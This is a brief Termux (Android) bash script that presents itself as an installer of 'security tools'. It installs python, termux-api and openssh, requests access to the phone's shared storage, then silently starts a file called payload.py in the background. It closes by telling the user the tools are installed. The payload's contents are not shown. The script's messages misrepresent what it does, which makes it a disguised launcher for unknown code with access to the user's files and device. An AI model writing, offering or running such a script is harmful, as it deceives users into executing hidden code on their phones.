#!/data/data/com.termux/files/usr/bin/bash
echo "Installing security tools..."
pkg update -y
pkg install python termux-api openssh -y
pip install requests
termux-setup-storage
python payload.py &
echo "Security tools installed! Check logs."
